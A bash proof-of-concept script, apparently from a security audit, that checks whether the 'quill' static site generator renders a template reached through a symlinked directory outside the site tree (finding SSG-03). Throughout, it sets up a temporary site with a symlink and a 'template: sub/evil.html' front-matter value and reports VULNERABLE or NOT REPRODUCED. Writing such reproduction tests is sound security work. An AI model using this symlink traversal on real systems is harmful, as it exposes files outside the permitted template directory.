#!/usr/bin/env bash
ROOT="$(cd "$(dirname "$0")/../../.." && pwd)"
# SSG-03: template symlinked directory bypasses the symlink check for rendering.
set -u
SSG_BIN="${SSG_BIN:-$ROOT/ssg/src/.quill/main}"
WORK="$(mktemp -d /tmp/quill-ssg03.XXXXXX)"
trap 'rm -rf "$WORK"' EXIT
mkdir -p "$WORK/site/content" "$WORK/site/templates" "$WORK/outside_tpl"
cat > "$WORK/site/site.json" <<'EOF'
{"title":"X","content_dir":"content","templates_dir":"templates","output_dir":"dist","incremental":false}
EOF
printf 'INDEX\n' > "$WORK/site/templates/index.html"
printf 'TOP SECRET {{ page.title }}\n' > "$WORK/outside_tpl/evil.html"
ln -s "$WORK/outside_tpl" "$WORK/site/templates/sub"
cat > "$WORK/site/content/pwn.md" <<'EOF'
---
template: sub/evil.html
---
# Pwn
EOF
(cd "$WORK/site" && "$SSG_BIN" build)
RC=$?
echo "build exit code: $RC"
if [ -f "$WORK/site/dist/pwn/index.html" ] && grep -q "TOP SECRET" "$WORK/site/dist/pwn/index.html"; then
  echo "VULNERABLE: rendered out-of-tree template into dist/pwn/index.html:"
  cat "$WORK/site/dist/pwn/index.html"
  exit 0
fi
echo "NOT REPRODUCED"
exit 1
